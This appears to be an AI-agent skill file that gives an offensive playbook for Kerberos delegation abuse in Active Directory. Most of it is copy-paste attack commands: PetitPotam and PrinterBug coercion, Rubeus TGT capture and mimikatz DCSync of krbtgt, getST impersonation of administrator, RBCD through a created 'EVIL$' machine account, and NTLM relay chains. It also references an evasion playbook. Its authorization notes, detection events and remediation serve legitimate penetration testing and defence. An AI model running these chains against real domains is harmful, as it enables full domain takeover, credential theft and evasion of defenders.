---
name: godmode-delegation-abuse
description: "Kerberos delegation abuse for authorized AD engagements: exploit unconstrained delegation (TGT capture + coercion), constrained delegation (S4U2self/S4U2proxy, protocol transition, alternate-service-name trick), and resource-based constrained delegation (RBCD via writable msDS-AllowedToActOnBehalfOfOtherIdentity + machine-account creation). Covers authentication coercion (PetitPotam/MS-EFSRPC, PrinterBug/MS-RPRN, DFSCoerce, ShadowCoerce, Coercer), NTLM/Kerberos relay chains (ntlmrelayx, krbrelayx), CVE-2025-33073 Kerberos reflection, and Rubeus/impacket getST workflows. Load when BloodHound shows delegation flags, you can write RBCD attributes, or you can coerce a DC/host to authenticate."
version: "1.2.0"
last_verified: "2026-12-25"
category: active-directory
surface: "On-prem Active Directory (Kerberos delegation)"
severity: critical
difficulty: advanced
triggers:
  - "kerberos delegation abuse"
  - "unconstrained delegation"
  - "constrained delegation s4u2proxy"
  - "rbcd resource based constrained delegation"
  - "petitpotam coercion"
  - "printerbug spoolsample"
  - "msds-allowedtoactonbehalfof"
  - "ntlm relay to ldap"
  - "coercer dfscoerce"
tags:
  - active-directory
  - kerberos
  - delegation
  - coercion
  - ntlm-relay
mitre:
  - T1558
  - T1550.003
  - T1187
  - T1557.001
  - T1134.001
cwe:
  - CWE-284
  - CWE-269
tools:
  - rubeus
  - impacket-getST
  - ntlmrelayx
  - krbrelayx
  - coercer
prerequisites:
  - godmode-rules-of-engagement
  - godmode-ad-recon
related:
  - godmode-adcs-abuse
  - godmode-ad-acl-abuse
  - godmode-dcsync-dcshadow
  - godmode-ad-persistence
  - godmode-netexec
authorization: required
sources:
  - title: "Elad Shamir — Wagging the Dog (RBCD / S4U abuse)"
    url: "https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html"
    date: "2019-01"
    kind: research
  - title: "The Hacker Recipes — Kerberos delegations"
    url: "https://www.thehacker.recipes/ad/movement/kerberos/delegations"
    kind: research
  - title: "harmj0y — S4U2Pwnage (constrained delegation)"
    url: "https://blog.harmj0y.net/activedirectory/s4u2pwnage/"
    kind: research
  - title: "Coercer — authentication coercion tool"
    url: "https://github.com/p0dalirius/Coercer"
    kind: tool
  - title: "krbrelayx / PrinterBug / PetitPotam (dirkjanm)"
    url: "https://github.com/dirkjanm/krbrelayx"
    kind: tool
  - title: "Synacktiv — NTLM reflection is dead, long live NTLM reflection (CVE-2025-33073)"
    url: "https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025-33073"
    date: "2025-06"
    kind: research
  - title: "Microsoft advisory — PetitPotam / CVE-2021-36942"
    url: "https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-36942"
    kind: advisory
  - title: "Akamai — BadSuccessor: Abusing dMSA to Escalate Privileges (CVE-2025-53779)"
    url: "https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory"
    date: "2025-05"
    kind: research
  - title: "Akamai — BadSuccessor is Dead: Analyzing the BadSuccessor Patch"
    url: "https://www.akamai.com/blog/security-research/badsuccessor-is-dead-analyzing-badsuccessor-patch"
    date: "2025-08"
    kind: research
  - title: "HackTricks — Constrained / Unconstrained / RBCD delegation"
    url: "https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/constrained-delegation"
    kind: research
---

# Kerberos Delegation Abuse

Delegation lets a service act on a user's behalf — and every delegation flavour is abusable when the configuration or ACLs are loose. Unconstrained delegation hands you any authenticating user's TGT; constrained delegation lets you impersonate arbitrary users to a target service via S4U; resource-based constrained delegation (RBCD) turns *write access to a computer object* into full impersonation. Combine any of these with an **authentication coercion** primitive (make a DC log in to you) and you get domain takeover from a single foothold.

> **Authorization:** Coercion, relay, and impersonation directly compromise privileged accounts and can disrupt services (coercion hits real hosts; relay touches LDAP/CS). Only run in written scope. Create machine accounts you clean up, impersonate for a safe read, and remove RBCD/delegation changes afterward. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Enumerate delegation** from recon/BloodHound: unconstrained computers, constrained delegation (`msDS-AllowedToDelegateTo`), RBCD targets you can write.
2. **Pick the primitive:** unconstrained → coerce a DC and capture its TGT; constrained → S4U impersonate to the allowed SPN; RBCD → write the attribute with a controlled account.
3. **Need a coercion?** PetitPotam / PrinterBug / DFSCoerce to force a target to authenticate to your relay or unconstrained host.
4. **Execute** (Rubeus/getST), obtain a ticket as a privileged user or as DC$.
5. **Escalate** (DCSync via DC$, or admin to the target) with a safe PoC.
6. **Clean up** (delete created machine accounts, clear RBCD attribute) and report.

---

## Enumerate Delegation

```powershell
# PowerView
Get-DomainComputer -Unconstrained | select name                       # TRUSTED_FOR_DELEGATION
Get-DomainComputer -TrustedToAuth | select name,msds-allowedtodelegateto   # constrained
Get-DomainUser -TrustedToAuth                                          # constrained on a user/svc
# RBCD: who is configured to act on behalf of whom
Get-DomainComputer | ?{$_.'msds-allowedtoactonbehalfofotheridentity'} | select name
```

```bash
# ldapsearch: unconstrained = UAC 0x80000 (524288); constrained = msDS-AllowedToDelegateTo present
ldapsearch ... '(userAccountControl:1.2.840.113556.1.4.803:=524288)' sAMAccountName
ldapsearch ... '(msDS-AllowedToDelegateTo=*)' sAMAccountName msDS-AllowedToDelegateTo
# NetExec
nxc ldap DC_IP -u user -p pass --find-delegation
```

---

## Authentication Coercion (feeds every relay/unconstrained chain)

Force a target (ideally a DC) to authenticate to a host you control. Each uses a different RPC interface — try several, because patches/config disable them individually.

```bash
# PetitPotam (MS-EFSRPC) — CVE-2021-36942; often works unauthenticated on older DCs
PetitPotam.py -u user -p pass -d domain.local <listener-ip> <target-dc-ip>
# PrinterBug / SpoolSample (MS-RPRN) — the print spooler
printerbug.py domain.local/user:pass@<target> <listener-ip>
# DFSCoerce (MS-DFSNM)
dfscoerce.py -u user -p pass -d domain.local <listener-ip> <target>
# ShadowCoerce (MS-FSRVP)
# Coercer — tries every known method automatically (best first choice)
coercer coerce -u user -p pass -d domain.local -t <target> -l <listener-ip>
```

Coercion is the glue: point the coerced auth at either an **NTLM/Kerberos relay** (→ LDAP/ADCS) or your **unconstrained-delegation host** (→ capture the TGT).

---

## Unconstrained Delegation

A computer with unconstrained delegation caches the **full TGT** of any account that authenticates to it. Compromise such a host (or coerce a DC to auth to it), and you extract the DC's TGT → DCSync.

```powershell
# On a compromised unconstrained host: monitor for and extract incoming TGTs
Rubeus.exe monitor /interval:5 /nowrap
# Coerce the DC to authenticate to this host (from attacker box):
#   printerbug.py domain.local/user:pass@dc <unconstrained-host>
# Rubeus captures DC$ TGT -> import and DCSync
Rubeus.exe ptt /ticket:<base64-DC-TGT>
mimikatz # lsadump::dcsync /user:domain\krbtgt
```

```bash
# Linux equivalent: krbrelayx in unconstrained mode listens for the coerced TGT
krbrelayx.py -aesKey <host-aes>        # decrypts incoming AP-REQ, extracts TGT
# then use the DC$ TGT with secretsdump for DCSync
```

The printer bug + a DC + any unconstrained host = classic DA. Patched spooler/EFSRPC may force you to another coercion method.

---

## Constrained Delegation (S4U2self / S4U2proxy)

An account with `msDS-AllowedToDelegateTo` set can request, via **S4U2self** then **S4U2proxy**, a service ticket **as any user** to the listed SPN(s). If you control that account (e.g. you cracked its password or it's a machine you own), you impersonate Domain Admin to the target service.

```bash
# Impacket getST: impersonate administrator to the allowed service (needs the delegating account's creds/hash)
getST.py -spn 'cifs/target.domain.local' -impersonate administrator \
  -dc-ip DC_IP 'domain.local/svc-web:Password123'
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass administrator@target.domain.local        # proof: admin on target
```

```powershell
# Rubeus
Rubeus.exe s4u /user:svc-web /rc4:<NTLM> /impersonateuser:administrator \
  /msdsspn:'cifs/target.domain.local' /ptt
```

**Alternate-service-name trick:** the service name (sname) sits in the unencrypted part of a service ticket and the target service does not check it against the SPN that was requested, so a ticket for `cifs/target` can be swapped to `host/`, `http/`, `ldap/`, `mssql/` on the same host — one allowed SPN often yields many usable services (e.g. `ldap/dc` → DCSync). Rubeus `/altservice:ldap,host,cifs`.

**Protocol transition vs Kerberos-only constrained delegation:** S4U2self returns a *forwardable* ticket only when the requesting account has `TRUSTED_TO_AUTH_FOR_DELEGATION` (protocol transition, "use any authentication protocol"), and the impersonated user is not marked sensitive or in Protected Users. Classic S4U2proxy requires that forwardable ticket, so with protocol transition you can impersonate without the user ever authenticating. With Kerberos-only constrained delegation the S4U2self ticket comes back non-forwardable and S4U2proxy to `msDS-AllowedToDelegateTo` fails. The documented workaround (Shamir, *Wagging the Dog*) uses RBCD: S4U2proxy for *resource-based* delegation accepts a non-forwardable ticket and returns a forwardable one. Configure RBCD from an account you control to the constrained-delegation service account, run S4U2self + S4U2proxy against that service to get a forwardable ticket, then pass it as the additional ticket in the constrained S4U2proxy (`getST.py ... -additional-ticket ticket.ccache`, Rubeus `s4u /tgs:`). The older Bronze Bit flag-flip (CVE-2020-17049) is patched; Microsoft moved the fix to enforcement in 2021 updates.

---

## Resource-Based Constrained Delegation (RBCD)

The most common delegation win today. If you can **write `msDS-AllowedToActOnBehalfOfOtherIdentity`** on a target computer (BloodHound: GenericAll/GenericWrite/WriteDACL over the computer → `godmode-ad-acl-abuse`), configure *your controlled account* to act on behalf of users to that computer, then S4U to impersonate anyone (e.g. local admin) on it.

```bash
# 1. Get a controlled account with an SPN. If MachineAccountQuota>0, create one:
addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ss123' -dc-ip DC_IP domain.local/user:pass
# 2. Set RBCD: EVIL$ may act on behalf of others TO the target
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write \
  -dc-ip DC_IP domain.local/user:pass
# 3. S4U: impersonate administrator to the target via EVIL$
getST.py -spn 'cifs/target.domain.local' -impersonate administrator \
  -dc-ip DC_IP 'domain.local/EVIL$:P@ss123'
export KRB5CCNAME=administrator.ccache
nxc smb target.domain.local -k --sam                       # proof: admin on target
# 4. CLEANUP: clear the attribute and delete the machine account
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action flush -dc-ip DC_IP domain.local/user:pass
addcomputer.py -computer-name 'EVIL$' -delete -dc-ip DC_IP domain.local/user:pass
```

```powershell
# Windows equivalent: PowerView to write the attribute, Rubeus to S4U
$sid = (Get-DomainComputer EVIL).objectsid
# ... build SD with that SID, set msDS-AllowedToActOnBehalfOfOtherIdentity on TARGET ...
Rubeus.exe s4u /user:EVIL$ /rc4:<hash> /impersonateuser:administrator /msdsspn:cifs/target /ptt
```

No creds to make a machine account? Use **Shadow Credentials** on a computer you can write (`godmode-ad-acl-abuse`) to get its hash, or an existing account you control as the `delegate-from`.

---

## dMSA / BadSuccessor (CVE-2025-53779, Windows Server 2025)

Windows Server 2025 introduced **delegated Managed Service Accounts (dMSA)**, which can "supersede" a predecessor account and inherit its privileges/keys via `msDS-ManagedAccountPrecededByLink`. **BadSuccessor** (Akamai, May 2025) abused this: with **`CreateChild` or write over an OU** (not Domain Admin), an attacker creates a dMSA, links it to any target — including a DC or Domain Admin — and the KDC hands the dMSA a key package containing the predecessor's keys, yielding immediate takeover. Akamai found ~91% of surveyed environments had non-admins able to run it in the default config.

```bash
# Pre-patch / residual: create a dMSA in a writable OU and link it to a privileged predecessor.
# Verify the DC's patch state (CVE-2025-53779, patched Aug 2025) before relying on this.
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add dmsa 'EVILDMSA' 'OU=Workstations,DC=domain,DC=local'
# Link to the target (msDS-ManagedAccountPrecededByLink) + set the supersession state, then
# authenticate as the dMSA and request its key package (KERB-DMSA-KEY-PACKAGE) to get the
# predecessor's keys. Tooling: SharpSuccessor / bloodyAD / native Set-ADServiceAccount.
```

**Patch state matters:** the Aug 2025 update (CVE-2025-53779) closes the full-takeover path, but Akamai notes residual scenarios (credential acquisition when you already control both principals). Chains from an OU-write ACL edge (`godmode-ad-acl-abuse`). Clean up any created dMSA.

---

## Relay Chains (coercion → LDAP/ADCS)

Coercion + relay bypasses the need to crack anything:

```bash
# Coerce a DC, relay its machine auth to LDAP, and set RBCD on the DC (needs LDAP signing OFF)
ntlmrelayx.py -t ldap://dc.domain.local --delegate-access --no-dump --no-da
#   then: PetitPotam.py <relay-ip> <dc-ip>   -> ntlmrelayx creates a computer & sets RBCD on the DC
# Coerce a DC, relay to AD CS web enrollment -> DC cert -> DCSync (ESC8, see godmode-adcs-abuse)
certipy relay -target http://ca.domain.local -template DomainController
#   then coerce the DC to the relay
```

**CVE-2025-33073** (Synacktiv/RedTeam Pentesting, patched Jun 2025) revived SMB-to-self Kerberos reflection: a coerced authentication can be reflected to gain SYSTEM on targets that don't enforce SMB signing. Synacktiv later reported a bypass of the June patch — treat SMB signing + coercion hardening as the real fix, not the patch alone.

---

## Bronze / Silver Tickets via Delegation

Once you have a service account's key (from constrained delegation, roasting, or RBCD), you can forge **silver tickets** (service tickets) to that service without touching the DC. Delegation-obtained `ldap/dc` or `cifs/dc` access often leads straight to DCSync (→ krbtgt → golden ticket). Ticket forgery and persistence are covered in `godmode-ad-persistence`; keep forged-ticket use inside scope.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-06 | **CVE-2025-33073** Kerberos/NTLM SMB reflection → SYSTEM | Hosts without SMB signing | Synacktiv; June patch later bypassed — enforce signing |
| 2021 | **PetitPotam (CVE-2021-36942)** MS-EFSRPC coercion | Unpatched DCs (often unauth) | pairs with ESC8 for DA-from-nothing |
| ongoing | **RBCD via writable computer object** (GenericWrite + MAQ>0) | Any writable computer | the most common modern delegation win |
| ongoing | **Alternate-service-name S4U swap** (`/altservice`) | Constrained delegation | one SPN → cifs/host/ldap/mssql on the host |
| ongoing | **DFSCoerce / ShadowCoerce / Coercer** as spooler/EFSRPC get patched | Various RPC interfaces | cycle methods when one is blocked |
| 2025-05 | **BadSuccessor (CVE-2025-53779)** — dMSA supersession from an OU-write edge → inherit a privileged account's keys | Windows Server 2025 dMSA | Akamai; patched Aug 2025, residual scenarios — verify patch state |
| 2025-06 | **CVE-2025-33073 patch is incomplete** — Synacktiv bypassed the June fix via RPC/DCOM and HTTP(WebClient) coercion paths | Hosts without SMB signing | enforce SMB signing, not the patch alone |

Verify CVEs and patch state against vendor advisories before reporting. CVE-2021-36942 (PetitPotam), CVE-2025-33073 (reflection), and CVE-2025-53779 (BadSuccessor/dMSA) are confirmed advisories.

---

## Command Arsenal

The commands above cover the common chains. The **full, copy-paste command arsenal** — every delegation route end-to-end (unconstrained TGT capture with Rubeus monitor/krbrelayx, constrained S4U with altservice swaps, RBCD create→write→S4U→cleanup), the complete coercion matrix (PetitPotam/PrinterBug/DFSCoerce/ShadowCoerce/Coercer/MS-FSRVP), relay chains to LDAP/ADCS, the dMSA/BadSuccessor flow, and enumeration one-liners — is in [`arsenal.md`](arsenal.md). Load it when a specific delegation primitive or coercion is in play.

## Bypass Playbook / OPSEC

The delegation evasion game is **coercion-method cycling** (each patched individually), signing/EPA prerequisite checks before any relay, MAQ-zero workarounds, honeypot-delegation awareness, and exact cleanup of created machine accounts and RBCD attributes. The full playbook — the coercion-method fallback order, LDAP/SMB-signing and EPA gating, Shadow-Creds alternative when MAQ=0, "sensitive/cannot be delegated" target avoidance, alternate-service-swap tricks, and tying each step to its 4769-S4U/4741/5136 observable — is in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- Impersonate a privileged user to the target service and prove it with a **single read** (`nxc smb target -k --shares`, an LDAP query, or `whoami`) — do not auto-DCSync unless in scope.
- For unconstrained/relay chains, show you obtained the DC$ TGT or set RBCD; don't dump the whole domain to "prove" it.
- **Clean up:** delete created machine accounts (`EVIL$`), flush the RBCD attribute, remove any delegation you set, stop relays/listeners. Record created SIDs so the client can verify removal.

## Detection / Defender View

- **Coercion:** inbound **MS-RPRN** (`RpcRemoteFindFirstPrinterChangeNotificationEx`), **MS-EFSRPC** (`EfsRpcOpenFileRaw` etc.), **MS-DFSNM**, **MS-FSRVP** calls to a DC from a non-admin host — RPC filters/firewall and Event logs catch these. A DC machine account authenticating *outbound* to a workstation is highly anomalous.
- **S4U / delegation:** Event **4769** service-ticket requests with S4U (the `Transited Services` field populated), especially a service account requesting tickets *as* privileged users. Event **4768/4769** for a machine account you just created.
- **RBCD:** Event **5136** writing `msDS-AllowedToActOnBehalfOfOtherIdentity`; Event **4741** (computer account created) for a new `*$` with MAQ — correlate the two within minutes.
- **Relay to LDAP:** sudden LDAP writes from a machine account (RBCD set on itself/others) following a coercion.
- **Honeytokens:** a decoy host with a monitored `msDS-AllowedToActOnBehalfOf…`; a honeypot unconstrained-delegation server that alerts on any TGT it receives.
- **Unconstrained:** DCs should not trust workstations/servers for unconstrained delegation — any non-DC with `TRUSTED_FOR_DELEGATION` is a red flag to inventory.

## Remediation

- **Set `ms-DS-MachineAccountQuota = 0`** — blocks attacker-created machine accounts used in RBCD and shadow-cred chains.
- **Eliminate unconstrained delegation** except on DCs; where required, add sensitive accounts to **Protected Users** / set "Account is sensitive and cannot be delegated" (`NOT_DELEGATED`).
- **Harden coercion:** patch (PetitPotam/spooler), disable the **Print Spooler** on DCs, apply **RPC filters** blocking MS-EFSRPC/MS-DFSNM from untrusted sources.
- **Enforce signing/EPA:** **LDAP signing + channel binding** (kills relay-to-LDAP), **SMB signing** (kills CVE-2025-33073 reflection), EPA on AD CS (kills ESC8).
- **Restrict who can write computer objects' delegation attributes** (prune GenericWrite/WriteDACL on computers).
- **Monitor 5136/4741/4769-S4U** and coercion RPC calls.

## Engagement Cheatsheet

```bash
# Enumerate
nxc ldap DC_IP -u user -p pass --find-delegation
# Unconstrained: coerce DC -> capture TGT
printerbug.py domain.local/user:pass@dc <unconstrained-host>     # Rubeus monitor on that host
# Constrained: S4U impersonate to allowed SPN (+ altservice swap)
getST.py -spn cifs/target -impersonate administrator -altservice ldap/target 'domain.local/svc:pass'   # one altservice per run
# RBCD (most common): create account -> set attr -> S4U -> clean up
addcomputer.py -computer-name EVIL$ -computer-pass P@ss123 domain.local/user:pass -dc-ip DC_IP
rbcd.py -delegate-from EVIL$ -delegate-to TARGET$ -action write domain.local/user:pass -dc-ip DC_IP
getST.py -spn cifs/target.domain.local -impersonate administrator 'domain.local/EVIL$:P@ss123'
nxc smb target.domain.local -k --shares                          # PoC
rbcd.py -delegate-from EVIL$ -delegate-to TARGET$ -action flush domain.local/user:pass -dc-ip DC_IP
addcomputer.py -computer-name 'EVIL$' -delete domain.local/user:pass -dc-ip DC_IP
# Coercion -> relay -> RBCD / ESC8 (see godmode-adcs-abuse)
```

## Pitfalls & OPSEC

- **Clean up machine accounts and RBCD attributes** — a leftover `EVIL$` with delegation is persistence you introduced and a clear detection.
- **MAQ = 0 blocks account creation** — then use Shadow Credentials on a writable computer or an account you already control as `delegate-from`.
- **Coercion methods get patched individually** — if PetitPotam fails, try spooler/DFSCoerce/ShadowCoerce via Coercer.
- **LDAP signing/channel binding breaks relay-to-LDAP**; SMB signing breaks reflection — check before relying on a relay chain.
- **"Sensitive / cannot be delegated" and Protected Users** block impersonation of those accounts via S4U — pick a different target.
- **Clock skew** >5 min breaks all Kerberos steps — sync to the DC.
- **Alternate-service swap is your friend** — don't give up because the allowed SPN "isn't useful"; try host/ldap/cifs/http/mssql.

## Key References

- ATT&CK: T1558 (steal/forge Kerberos tickets), T1550.003 (Pass the Ticket), T1187 (forced authentication), T1557.001 (NTLM relay), T1134.001.
- Elad Shamir — Wagging the Dog — https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html
- harmj0y — S4U2Pwnage — https://blog.harmj0y.net/activedirectory/s4u2pwnage/
- The Hacker Recipes — Kerberos delegations — https://www.thehacker.recipes/ad/movement/kerberos/delegations
- Coercer — https://github.com/p0dalirius/Coercer ; krbrelayx/PrinterBug/PetitPotam — https://github.com/dirkjanm/krbrelayx
- Synacktiv — CVE-2025-33073 analysis — https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025-33073
- Microsoft — CVE-2021-36942 (PetitPotam) — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-36942
- HackTricks — delegation — https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/constrained-delegation
